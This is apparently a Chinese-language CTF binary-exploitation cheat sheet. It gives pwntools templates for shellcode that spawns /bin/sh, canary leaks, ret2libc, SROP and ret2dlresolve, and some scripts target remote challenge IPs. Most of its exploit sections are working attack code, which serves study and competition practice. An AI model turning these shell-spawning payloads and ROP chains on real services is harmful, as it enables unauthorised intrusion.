# libc



## 配置libc

### 1. 工具准备

```shell
sudo apt update
sudo apt install -y patchelf wget
sudo wget https://github.com/io12/pwninit/releases/download/3.3.0/pwninit -O /usr/local/bin/pwninit
sudo chmod +x /usr/local/bin/pwninit
```



### 2. 配置libc

#### 2.1 无符号

```shell
pwninit --bin pwn --libc libc*
chmod +x ld*
```

#### 2.2 有符号

```shell
pwninit --bin pwn --libc libc* --ld ld*
chmod +x ld*
```



# 常用命令



## 1. 通用

### 1.1 信息搜集

```shell
file pwn
checksec pwn
```



## 2. 栈



## 3. 堆



## 4. 沙箱



# 汇编指令



## 1. leave

```assembly
mov rsp, rbp
pop rbp
(rsp += 8)
```



## 2. ret

```assembly
pop rip
(rsp += 8)
```



# 数据搜集



## 手动

```shell
strings -a -t x libc.so.6 | grep "/bin/sh"

ropper -f pwn --search "pop rsi; ret;"

readelf -s pwn | grep puts

objdump -R pwn | grep puts # got

objdump -d pwn | grep puts # plt

objdump -T libc.so.6 | grep puts # got

nm -D libc.so.6 | grep stdout

vmmap # libc

seccomp-tools dump ./pwn # libseccomp.so
```



## 脚本

```python
# r = remote("127.0.0.1", 12892)
r = process(["./pwn"])

elf = ELF("./pwn")
libc = ELF("libc.so.6")
rop = ROP([elf])

# gdb.attach(r, """b *0x40134A""")

cyclic(0xdeadbeef)

rop.find_gadget(["pop rdi", "ret"])[0]

next(libc.search('/bin/sh\x00'.encode()))

libc.sym["system"]
```



# sandbox



## seccomp



### 1. secommp-tools



#### 1.1 原理

**seccomp-tools**的原理是用`ptrace`启动程序让它正常跑起来，并`trace`目标程序

然后捕获`ptrace`系统调用，从该`syscall`的参数里拿到`struct sock_fprog`原始`BPF`指令数组，`BPF`反汇编成可读的`seccomp`规则也就是`disasm`

最后直接`detach /kill`进程



#### 1.2 模板

```shell
seccomp-tools dump ./pwn
```



# 脚本库



## 1. ctypes

### 1.1 rand

```python
from ctypes import *

libc = CDLL("libc.so.6")
libc.srand(int(time.time()))
rand = libc.rand()
```



# 绕过



## read()覆盖

```c
read(0,s[40],sizeof(s)) // 会覆盖s末尾的\x00
```

```c
fgets(s[40],sizeof(s),stdin) // 不会覆盖s末尾的\x00 -> fgets读取输入后会追加\x00 -> 边界清晰
```



## strstr()绕过

```c
if strstr(buf, "kale") {exit(0);} // 抓取第一个"kale"
```

```python
payload = b"\x00" + b"kale" # strstr() 读到\x00会停止
```



## 负数绕过



### 1. 例子一

```python
if i > 2: exit
s[i] = 1
if s[12] == 1: backdoor()
```

```shell
i ≡ 12 mod 2**64
i = 12 - 2**64 = 12 - 18,446,744,073,709,551,616 = -18,446,744,073,709,551,604
```



# 更换输出



## 1. 前置知识

```shell
0 → stdin  标准输入
1 → stdout 标准输出
2 → stderr 标准错误

close(1); # 关闭标准输出
```



## 2. 更换模板

```shell
exec 1>&0 # 将标准输出重定向到标准输入
```



# 数字打包



## 1. p??

```shell
int64 -> p64(-559038737)
```

```shell
int -> p32(-559038737)
```

```shell
int16 -> p16(-559038737)
```



## 2. pack

```shell
pack(-559038737, 32, endian='little', signed=True)
```



## 3. bytes

```shell
bytes([i]) # i ∈ (0,256)
```



# shellcode



## 1. 模板

### 1.1 跳转到真实物理地址

```python
from pwn import *

context(os="linux", arch="amd64")

r = remote("localhost", 8080)

payload = asm(shellcraft.sh())
payload += p64(backdoor_elf_addr)

r.sendlineafter("> \n".encode(), payload)

r.interactive()
r.close()
```



### 1.2 获取指定文件的内容

```python
from pwn import *

context(os="linux", arch="amd64")

r = remote("localhost", 8080)

shellcode = shellcraft.openat(0, "/flag", 0)
shellcode += shellcraft.sendfile(1, 3, 0, 0x100)

payload = asm(shellcode)

r.sendlineafter("> \n".encode(), payload)

r.interactive()
r.close()
```



### 1.3 获取Shell（自动）

```python
from pwn import *

context(os="linux", arch="amd64")

r = remote("localhost", 8080)

payload = asm(shellcraft.sh())

r.send(payload)

r.interactive()
r.close()
```



### 1.4 获取Shell（手动）

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
context.log_level = "debug"

r = remote("115.231.235.113", 30248)
# r = process(["./pwn"])

# execve("/bin/sh", NULL, NULL)
shellcode = asm(f'''
    xor rsi, rsi          # rsi = 0, argv = NULL
    mov rbx, {hex(u64(b'/bin/sh\x00'))}   # rbx = "/bin/sh" (null-terminated)
    push rbx              # 字符串入栈
    mov rdi, rsp          # rdi 指向 "/bin/sh"
    xor rdx, rdx          # rdx = 0, envp = NULL
    push 59
    pop rax               # rax = 59, execve
    syscall
''')

jump_rax_elf_addr = 0x400485
padding = 0x30 + 0x8

payload = shellcode.ljust(padding, b'a') + p64(jump_rax_elf_addr)

r.sendline(payload)

r.interactive()
r.close()
```



# canary

## 1. 泄露模板

```python
payload = cyclic(40 - 1) + b"|"
r.sendafter(b"name?", payload)

r.recvuntil(b"|")
canary = u64(r.recv(6).ljust(8, b'\x00'))
print("canary", hex(canary))
```



# ret2libc



## 1. 有libc文件

```shell
1. 泄露libc_addr
2. 查找libc_offset
3. 计算libc_base
4. 查找one_gadget_libc_offset
5. 计算one_gadget_libc_addr
6. 执行one_gadget_libc_addr
```



## 2. 无libc文件

### 2.1 LibcSearcher

```python
from LibcSearcher import LibcSearcher

payload = cyclic(0x20)
payload += p64(0xdeadbeef)
payload += p64(ret_elf_addr) + p64(pop_rdi_ret_elf_addr) + p64(puts_got_elf_addr) + p64(puts_plt_elf_addr)
payload += p64(ret_elf_addr) + p64(vuln_elf_addr)
r.sendafter("payload: ".encode(), payload)

puts_got_libc_addr = u64(r.recvuntil('\x7f'.encode(), drop=False)[-6:].ljust(8, '\x00'.encode()))
print("puts_got_libc_addr", hex(puts_got_libc_addr))

sleep(1)

payload = cyclic(0x20)
payload += p64(0xdeadbeef)
payload += p64(ret_elf_addr) + p64(pop_rdi_ret_elf_addr) + p64(read_got_elf_addr) + p64(puts_plt_elf_addr)
payload += p64(ret_elf_addr) + p64(vuln_elf_addr)
r.sendafter("payload:".encode(), payload)

read_got_libc_addr = u64(r.recvuntil('\x7f'.encode(), drop=False)[-6:].ljust(8, '\x00'.encode()))
print("read_got_libc_addr", hex(read_got_libc_addr))

libc = LibcSearcher("puts", puts_got_libc_addr)
libc.add_condition("read", read_got_libc_addr)

# libc.select_libc(0)

puts_libc_offset = libc.dump("puts")
libc_base_addr = puts_got_libc_addr - puts_libc_offset

system_libc_addr = libc_base_addr + libc.dump("system")
bin_sh_libc_addr = libc_base_addr + libc.dump("str_bin_sh")

payload = cyclic(0x20)
payload += p64(0xdeadbeef)
payload += p64(pop_rdi_ret_elf_addr) + p64(bin_sh_libc_addr) + p64(ret_elf_addr) + p64(system_libc_addr)
r.sendafter("payload:".encode(), payload)
```



### 2.2 DynELF

```python
def leak_got_libc_addr(addr):
    payload = cyclic(0x6C)
    payload += p32(0xdeadbeef)
    payload += p32(elf.plt["write"])
    payload += p32(main_elf_addr)
    payload += p32(1)
    payload += p32(addr)
    payload += p32(4)
    r.sendafter(b"~!\n", payload)
    return r.recv(4)

dnyELF = DynELF(leak_got_libc_addr, elf=elf) # type: ignore
system_libc_addr = dnyELF.lookup("system", "libc")

payload = cyclic(0x6C)
payload += p32(0xdeadbeef)
payload += p32(elf.plt["read"]) + p32(main_elf_addr) + p32(0) + p32(elf.bss() + 0x200) + p32(8)
r.sendafter(b"~!\n", payload)

r.send(b"/bin/sh\x00")

payload = cyclic(0x6C)
payload += p32(0xdeadbeef)
payload += p32(system_libc_addr) + p32(rop.find_gadget(["ret"])[0]) + p32(elf.bss() + 0x200)
r.sendafter(b"~!\n", payload)
```



# SROP

## 1. 模板

```python
bin_sh_elf_addr = 0x403033
syscall_ret_elf_addr = 0x401077

frame = SigreturnFrame(kernel="amd64")
frame.rax = 59
frame.rdi = bin_sh_elf_addr
frame.rsi = 0
frame.rdx = 0
frame.rip = syscall_ret_elf_addr

payload = cyclic(0x10)
payload += p64(0xdeadbeef)
payload += p64(syscall_ret_elf_addr)
payload += p64(syscall_ret_elf_addr)
payload += bytes(frame)
r.send(payload)

sleep(2)

r.send(cyclic(15))
```



# fmt



## 1. 栈上fmt



## 2. 非栈fmt



# Heap



## 1. 前置知识

### 1.1 教程

```html
https://blog.csdn.net/hnytgl/article/details/161080490
```

### 1.2 Chunk

```shell

```

### 1.3 Bin

- tcache
- fastbin
- small bin
- large bin
- unsorted bin



## 2. 堆覆盖

### 2.1 教程

```html
https://www.cnblogs.com/37blog/p/17808141.html
```



## 3. UAF

### 3.1 教程

```html
https://www.cnblogs.com/37blog/p/17808141.html
```



# ret2dlresolve



## 模板

```python
from pwn import *

context.os = "linux"
context.arch = "amd64"
# context.log_level = "debug"

r = remote("110.42.47.164", 28215)
# r = process(["./pwn_patched"])

elf = ELF("./pwn_patched")
libc = ELF("./libc.so.6")
rop = ROP([elf])

# gdb.attach(r, """
# b *0x40139c
# """)

pop_rdi_ret_elf_addr = rop.find_gadget(["pop rdi", "ret"])[0]

bss_elf_addr = 0x404040
my_bss_elf_addr = 0x404040 + 0xe10

stdout_got_elf_addr = 0x404040
plt_elf_addr = 0x401020

shellcode_elf_addr = 0x40138B
go_elf_addr = 0x401364
ret_elf_addr = 0x401387

payload = cyclic(0x50)
payload += p64(my_bss_elf_addr)
payload += p64(shellcode_elf_addr)
r.send(payload)

sleep(2)

dl = Ret2dlresolvePayload(elf, symbol="puts", args=[stdout_got_elf_addr], data_addr=my_bss_elf_addr - 0x50)

payload = dl.payload.ljust(0x50, b"\x00")
payload += p64(my_bss_elf_addr)
payload += p64(pop_rdi_ret_elf_addr) + p64(stdout_got_elf_addr) + p64(plt_elf_addr) + p64(dl.reloc_index)
payload += p64(go_elf_addr)
r.send(payload)

stdout_got_libc_addr = u64(r.recvn(6).ljust(8, b"\x00"))
libc_base_addr = stdout_got_libc_addr - 0x21b780

print("stdout_got_libc_addr", hex(stdout_got_libc_addr))
print("libc_base_addr", hex(libc_base_addr))

r.interactive()
r.close()
```
